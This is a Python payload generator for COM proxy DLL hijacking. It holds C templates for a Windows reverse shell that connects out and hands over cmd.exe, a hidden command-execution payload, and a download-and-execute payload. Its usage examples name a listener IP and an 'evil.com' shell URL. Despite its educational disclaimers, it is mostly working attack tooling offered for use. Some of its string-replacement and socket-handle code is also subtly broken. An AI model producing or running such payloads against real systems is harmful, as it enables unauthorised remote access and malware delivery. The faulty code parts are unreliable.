#!/usr/bin/env python3
"""
generate_payload.py - Payload Code Generator for COM Proxy DLL

Educational tool for cybersecurity research and penetration testing.
Generates C code for various payload types to be embedded in proxy DLLs.

WARNING: Use only in authorized environments for legitimate security research.
Unauthorized use may violate computer crime laws.

Author: Security Research Team
License: Educational Use Only
"""

import argparse
import sys
import os
import textwrap
from datetime import datetime
from typing import Optional, Dict, Any

# Payload templates
TEMPLATES = {
    'message_box': r'''/*
 * Message Box Payload
 * Displays a Windows message box when the DLL is loaded.
 * 
 * Architecture: x86/x64 compatible
 * Dependencies: user32.lib
 */

#include <windows.h>

#ifndef PAYLOAD_MESSAGE
#define PAYLOAD_MESSAGE L"COM Proxy DLL Loaded Successfully"
#endif

#ifndef PAYLOAD_TITLE
#define PAYLOAD_TITLE L"System Notification"
#endif

#ifndef PAYLOAD_TYPE
#define PAYLOAD_TYPE MB_OK | MB_ICONINFORMATION
#endif

static DWORD WINAPI PayloadThread(LPVOID lpParam) {
    (void)lpParam; // Unused parameter
    
    MessageBoxW(
        NULL,
        PAYLOAD_MESSAGE,
        PAYLOAD_TITLE,
        PAYLOAD_TYPE
    );
    
    return 0;
}

BOOL ExecutePayload(void) {
    // Create thread to avoid blocking DllMain
    HANDLE hThread = CreateThread(
        NULL,
        0,
        PayloadThread,
        NULL,
        0,
        NULL
    );
    
    if (hThread == NULL) {
        // Fallback: execute synchronously
        PayloadThread(NULL);
        return GetLastError() == 0;
    }
    
    // Don't wait for thread to complete
    CloseHandle(hThread);
    return TRUE;
}
''',

    'reverse_shell': r'''/*
 * Reverse Shell Payload
 * Establishes a reverse TCP shell connection to the specified host.
 * 
 * Architecture: x86/x64 compatible
 * Dependencies: ws2_32.lib
 * 
 * WARNING: This is for educational purposes only.
 * Unauthorized use is illegal and unethical.
 */

#include <windows.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <stdio.h>

#pragma comment(lib, "ws2_32.lib")

#ifndef REVERSE_SHELL_IP
#define REVERSE_SHELL_IP "127.0.0.1"
#endif

#ifndef REVERSE_SHELL_PORT
#define REVERSE_SHELL_PORT 4444
#endif

#ifndef REVERSE_SHELL_CMD
#define REVERSE_SHELL_CMD L"cmd.exe"
#endif

static BOOL InitializeWinsock(WSADATA* wsaData) {
    if (WSAStartup(MAKEWORD(2, 2), wsaData) != 0) {
        return FALSE;
    }
    return TRUE;
}

static SOCKET CreateConnection(const char* ip, int port) {
    SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (sock == INVALID_SOCKET) {
        return INVALID_SOCKET;
    }
    
    struct sockaddr_in server;
    server.sin_family = AF_INET;
    server.sin_port = htons((u_short)port);
    
    if (inet_pton(AF_INET, ip, &server.sin_addr) <= 0) {
        closesocket(sock);
        return INVALID_SOCKET;
    }
    
    if (connect(sock, (struct sockaddr*)&server, sizeof(server)) == SOCKET_ERROR) {
        closesocket(sock);
        return INVALID_SOCKET;
    }
    
    return sock;
}

static DWORD WINAPI ReverseShellThread(LPVOID lpParam) {
    (void)lpParam;
    
    WSADATA wsaData;
    if (!InitializeWinsock(&wsaData)) {
        return 1;
    }
    
    SOCKET sock = CreateConnection(REVERSE_SHELL_IP, REVERSE_SHELL_PORT);
    if (sock == INVALID_SOCKET) {
        WSACleanup();
        return 1;
    }
    
    // Set up process information and startup info
    PROCESS_INFORMATION pi;
    STARTUPINFOW si;
    ZeroMemory(&pi, sizeof(pi));
    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    
    // Redirect stdin/stdout/stderr to the socket
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdInput = (HANDLE)_get_osfhandle(_open_osfhandle((intptr_t)sock, 0));
    si.hStdOutput = (HANDLE)_get_osfhandle(_open_osfhandle((intptr_t)sock, 0));
    si.hStdError = (HANDLE)_get_osfhandle(_open_osfhandle((intptr_t)sock, 0));
    
    // Create cmd.exe process
    if (!CreateProcessW(
            NULL,
            REVERSE_SHELL_CMD,
            NULL,
            NULL,
            TRUE,
            CREATE_NO_WINDOW,
            NULL,
            NULL,
            &si,
            &pi
        )) {
        closesocket(sock);
        WSACleanup();
        return 1;
    }
    
    // Wait for process to complete
    WaitForSingleObject(pi.hProcess, INFINITE);
    
    // Cleanup
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    closesocket(sock);
    WSACleanup();
    
    return 0;
}

BOOL ExecutePayload(void) {
    // Create thread to avoid blocking DllMain
    HANDLE hThread = CreateThread(
        NULL,
        0,
        ReverseShellThread,
        NULL,
        0,
        NULL
    );
    
    if (hThread == NULL) {
        return FALSE;
    }
    
    // Don't wait for thread to complete
    CloseHandle(hThread);
    return TRUE;
}
''',

    'cmd_exec': r'''/*
 * Command Execution Payload
 * Executes a specified command using cmd.exe.
 * 
 * Architecture: x86/x64 compatible
 * Dependencies: None (standard Windows API)
 */

#include <windows.h>

#ifndef CMD_EXEC_COMMAND
#define CMD_EXEC_COMMAND L"cmd.exe /c echo COM Proxy executed > %TEMP%\\proxy_log.txt"
#endif

#ifndef CMD_EXEC_HIDDEN
#define CMD_EXEC_HIDDEN TRUE
#endif

static DWORD WINAPI CmdExecThread(LPVOID lpParam) {
    (void)lpParam;
    
    PROCESS_INFORMATION pi;
    STARTUPINFOW si;
    
    ZeroMemory(&pi, sizeof(pi));
    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    
    // Make window hidden if requested
    if (CMD_EXEC_HIDDEN) {
        si.dwFlags = STARTF_USESHOWWINDOW;
        si.wShowWindow = SW_HIDE;
    }
    
    // Create a mutable copy of the command
    wchar_t cmd[] = CMD_EXEC_COMMAND;
    
    if (!CreateProcessW(
            NULL,           // Application name
            cmd,            // Command line
            NULL,           // Process security attributes
            NULL,           // Thread security attributes
            FALSE,          // Inherit handles
            CREATE_NO_WINDOW, // Creation flags
            NULL,           // Environment
            NULL,           // Current directory
            &si,            // Startup info
            &pi             // Process information
        )) {
        return GetLastError();
    }
    
    // Optionally wait for completion (comment out for async execution)
    // WaitForSingleObject(pi.hProcess, INFINITE);
    
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    
    return 0;
}

BOOL ExecutePayload(void) {
    HANDLE hThread = CreateThread(
        NULL,
        0,
        CmdExecThread,
        NULL,
        0,
        NULL
    );
    
    if (hThread == NULL) {
        return FALSE;
    }
    
    CloseHandle(hThread);
    return TRUE;
}
''',

    'download_exec': r'''/*
 * Download and Execute Payload
 * Downloads a file from a URL and executes it.
 * 
 * Architecture: x86/x64 compatible
 * Dependencies: urlmon.lib
 * 
 * WARNING: Highly detectable by antivirus.
 * For educational purposes only.
 */

#include <windows.h>
#include <urlmon.h>

#pragma comment(lib, "urlmon.lib")

#ifndef DOWNLOAD_URL
#define DOWNLOAD_URL L"https://example.com/payload.exe"
#endif

#ifndef DOWNLOAD_PATH
#define DOWNLOAD_PATH L"%TEMP%\\payload.exe"
#endif

#ifndef EXECUTE_AFTER_DOWNLOAD
#define EXECUTE_AFTER_DOWNLOAD TRUE
#endif

static DWORD WINAPI DownloadExecThread(LPVOID lpParam) {
    (void)lpParam;
    
    // Expand environment variables in download path
    wchar_t expandedPath[MAX_PATH];
    ExpandEnvironmentStringsW(DOWNLOAD_PATH, expandedPath, MAX_PATH);
    
    // Delete existing file if present
    DeleteFileW(expandedPath);
    
    // Download the file
    HRESULT hr = URLDownloadToFileW(
        NULL,
        DOWNLOAD_URL,
        expandedPath,
        0,
        NULL
    );
    
    if (FAILED(hr)) {
        return hr;
    }
    
#if EXECUTE_AFTER_DOWNLOAD
    // Execute the downloaded file
    SHELLEXECUTEINFOW sei;
    ZeroMemory(&sei, sizeof(sei));
    sei.cbSize = sizeof(sei);
    sei.fMask = SEE_MASK_NOCLOSEPROCESS;
    sei.lpFile = expandedPath;
    sei.nShow = SW_HIDE;
    
    if (!ShellExecuteExW(&sei)) {
        return GetLastError();
    }
    
    // Optionally wait for execution
    // WaitForSingleObject(sei.hProcess, INFINITE);
    // CloseHandle(sei.hProcess);
#endif
    
    return 0;
}

BOOL ExecutePayload(void) {
    HANDLE hThread = CreateThread(
        NULL,
        0,
        DownloadExecThread,
        NULL,
        0,
        NULL
    );
    
    if (hThread == NULL) {
        return FALSE;
    }
    
    CloseHandle(hThread);
    return TRUE;
}
'''
}

def generate_message_box(args) -> str:
    """Generate message box payload with custom parameters."""
    template = TEMPLATES['message_box']
    
    # Replace defines with user values
    replacements = {
        'PAYLOAD_MESSAGE': f'L"{args.message}"',
        'PAYLOAD_TITLE': f'L"{args.title}"',
    }
    
    mb_types = {
        'ok': 'MB_OK',
        'okcancel': 'MB_OKCANCEL',
        'yesno': 'MB_YESNO',
        'yesnocancel': 'MB_YESNOCANCEL',
    }
    
    icon_types = {
        'none': '',
        'info': '| MB_ICONINFORMATION',
        'warning': '| MB_ICONWARNING',
        'error': '| MB_ICONERROR',
        'question': '| MB_ICONQUESTION',
    }
    
    mb_type = mb_types.get(args.mb_type.lower(), 'MB_OK')
    icon = icon_types.get(args.icon.lower(), '')
    replacements['PAYLOAD_TYPE'] = f'{mb_type}{icon}'
    
    for key, value in replacements.items():
        template = template.replace(f'#define {key} L"..."', f'#define {key} {value}')
        template = template.replace(f'#define {key} MB_OK', f'#define {key} {value}')
    
    return template

def generate_reverse_shell(args) -> str:
    """Generate reverse shell payload with custom IP and port."""
    template = TEMPLATES['reverse_shell']
    
    replacements = {
        'REVERSE_SHELL_IP': f'"{args.ip}"',
        'REVERSE_SHELL_PORT': str(args.port),
        'REVERSE_SHELL_CMD': f'L"{args.cmd}"',
    }
    
    for key, value in replacements.items():
        template = template.replace(f'#define {key} "..."', f'#define {key} {value}')
        template = template.replace(f'#define {key} 4444', f'#define {key} {value}')
        template = template.replace(f'#define {key} L"cmd.exe"', f'#define {key} {value}')
    
    return template

def generate_cmd_exec(args) -> str:
    """Generate command execution payload."""
    template = TEMPLATES['cmd_exec']
    
    # Escape quotes in command
    escaped_cmd = args.command.replace('"', '\\"')
    
    replacements = {
        'CMD_EXEC_COMMAND': f'L"{escaped_cmd}"',
        'CMD_EXEC_HIDDEN': 'TRUE' if args.hidden else 'FALSE',
    }
    
    for key, value in replacements.items():
        template = template.replace(f'#define {key} L"..."', f'#define {key} {value}')
        template = template.replace(f'#define {key} TRUE', f'#define {key} {value}')
    
    return template

def generate_download_exec(args) -> str:
    """Generate download and execute payload."""
    template = TEMPLATES['download_exec']
    
    replacements = {
        'DOWNLOAD_URL': f'L"{args.url}"',
        'DOWNLOAD_PATH': f'L"{args.path}"',
        'EXECUTE_AFTER_DOWNLOAD': 'TRUE' if args.execute else 'FALSE',
    }
    
    for key, value in replacements.items():
        template = template.replace(f'#define {key} L"..."', f'#define {key} {value}')
        template = template.replace(f'#define {key} TRUE', f'#define {key} {value}')
    
    return template

def add_header_comment(code: str, args) -> str:
    """Add educational warning and metadata header."""
    header = f'''/*
 * ============================================================================
 * AUTO-GENERATED PAYLOAD CODE
 * ============================================================================
 * Generated: {datetime.now().strftime("%Y-%m-%d %H:%M:%S")}
 * Payload Type: {args.type}
 * Generator: generate_payload.py
 * 
 * WARNING: THIS CODE IS FOR EDUCATIONAL AND RESEARCH PURPOSES ONLY.
 * 
 * This code is intended for:
 * - Authorized penetration testing
 * - Security research in controlled environments
 * - Educational demonstrations of Windows internals
 * - Red team exercises with proper authorization
 * 
 * UNAUTHORIZED USE IS ILLEGAL AND MAY VIOLATE:
 * - Computer Fraud and Abuse Act (CFAA)
 * - Local computer crime laws
 * - Terms of service agreements
 * 
 * The authors assume no responsibility for misuse of this code.
 * Always obtain written authorization before testing.
 * ============================================================================
 */

'''
    return header + code

def validate_args(args) -> bool:
    """Validate command-line arguments based on payload type."""
    if args.type == 'reverse_shell':
        if not args.ip:
            print("[ERROR] --ip is required for reverse_shell payload", file=sys.stderr)
            return False
        if not args.port or args.port < 1 or args.port > 65535:
            print("[ERROR] --port must be between 1 and 65535 for reverse_shell", file=sys.stderr)
            return False
    
    elif args.type == 'cmd_exec':
        if not args.command:
            print("[ERROR] --command is required for cmd_exec payload", file=sys.stderr)
            return False
    
    elif args.type == 'download_exec':
        if not args.url:
            print("[ERROR] --url is required for download_exec payload", file=sys.stderr)
            return False
    
    return True

def main():
    parser = argparse.ArgumentParser(
        description='Generate payload code for COM Proxy DLL',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Examples:
  %(prog)s --type message_box --message "Hello" --title "Test"
  %(prog)s --type reverse_shell --ip 10.10.1.5 --port 4444
  %(prog)s --type cmd_exec --command "calc.exe"
  %(prog)s --type download_exec --url "http://evil.com/shell.exe" --path "%TEMP%\\\\shell.exe"

Payload Types:
  message_box      - Display a Windows message box
  reverse_shell    - Establish reverse TCP shell (educational only)
  cmd_exec         - Execute a command locally
  download_exec    - Download and execute a file

WARNING: Use only in authorized environments for legitimate security research.
        '''
    )
    
    # Required arguments
    parser.add_argument(
        '--type', '-t',
        required=True,
        choices=['message_box', 'reverse_shell', 'cmd_exec', 'download_exec'],
        help='Type of payload to generate'
    )
    
    parser.add_argument(
        '--output', '-o',
        required=True,
        help='Output file path for generated C code'
    )
    
    # Message box options
    parser.add_argument('--message', '-m', default='COM Proxy DLL Loaded', 
                        help='Message box text (default: "COM Proxy DLL Loaded")')
    parser.add_argument('--title', default='System Notification',
                        help='Message box title (default: "System Notification")')
    parser.add_argument('--mb-type', choices=['ok', 'okcancel', 'yesno', 'yesnocancel'],
                        default='ok', help='Message box button type')
    parser.add_argument('--icon', choices=['none', 'info', 'warning', 'error', 'question'],
                        default='info', help='Message box icon type')
    
    # Reverse shell options
    parser.add_argument('--ip', help='Reverse shell listener IP address')
    parser.add_argument('--port', type=int, help='Reverse shell listener port')
    parser.add_argument('--cmd', default='cmd.exe',
                        help='Command to execute in reverse shell (default: cmd.exe)')
    
    # CMD exec options
    parser.add_argument('--command', '-c', help='Command to execute')
    parser.add_argument('--hidden', action='store_true',
                        help='Hide command window (default: hidden)')
    
    # Download exec options
    parser.add_argument('--url', '-u', help='URL to download from')
    parser.add_argument('--path', '-p', default='%TEMP%\\payload.exe',
                        help='Local path to save downloaded file')
    parser.add_argument('--execute', action='store_true', default=True,
                        help='Execute after download (default: true)')
    parser.add_argument('--no-execute', dest='execute', action='store_false',
                        help='Download only, do not execute')
    
    # General options
    parser.add_argument('--verbose', '-v', action='store_true',
                        help='Enable verbose output')
    parser.add_argument('--force', '-f', action='store_true',
                        help='Overwrite existing output file')
    
    args = parser.parse_args()
    
    # Validate arguments
    if not validate_args(args):
        sys.exit(1)
    
    # Check if output file exists
    if os.path.exists(args.output) and not args.force:
        print(f"[ERROR] Output file '{args.output}' already exists. Use --force to overwrite.", 
              file=sys.stderr)
        sys.exit(1)
    
    # Generate payload based on type
    generators = {
        'message_box': generate_message_box,
        'reverse_shell': generate_reverse_shell,
        'cmd_exec': generate_cmd_exec,
        'download_exec': generate_download_exec,
    }
    
    if args.verbose:
        print(f"[*] Generating {args.type} payload...")
    
    try:
        code = generators[args.type](args)
        code = add_header_comment(code, args)
        
        # Write to output file
        with open(args.output, 'w', encoding='utf-8') as f:
            f.write(code)
        
        if args.verbose:
            print(f"[*] Payload generated successfully!")
        
        print(f"[+] Payload written to: {args.output}")
        print(f"[+] Payload type: {args.type}")
        
        # Print summary based on type
        if args.type == 'message_box':
            print(f"    Message: {args.message}")
            print(f"    Title: {args.title}")
        elif args.type == 'reverse_shell':
            print(f"    Target: {args.ip}:{args.port}")
            print(f"    Command: {args.cmd}")
        elif args.type == 'cmd_exec':
            print(f"    Command: {args.command}")
            print(f"    Hidden: {args.hidden}")
        elif args.type == 'download_exec':
            print(f"    URL: {args.url}")
            print(f"    Path: {args.path}")
            print(f"    Execute: {args.execute}")
        
        print("\n[!] WARNING: Use only in authorized environments.")
        print("[!] This code is for educational and research purposes only.")
        
    except Exception as e:
        print(f"[ERROR] Failed to generate payload: {e}", file=sys.stderr)
        sys.exit(1)

if __name__ == '__main__':
    main()
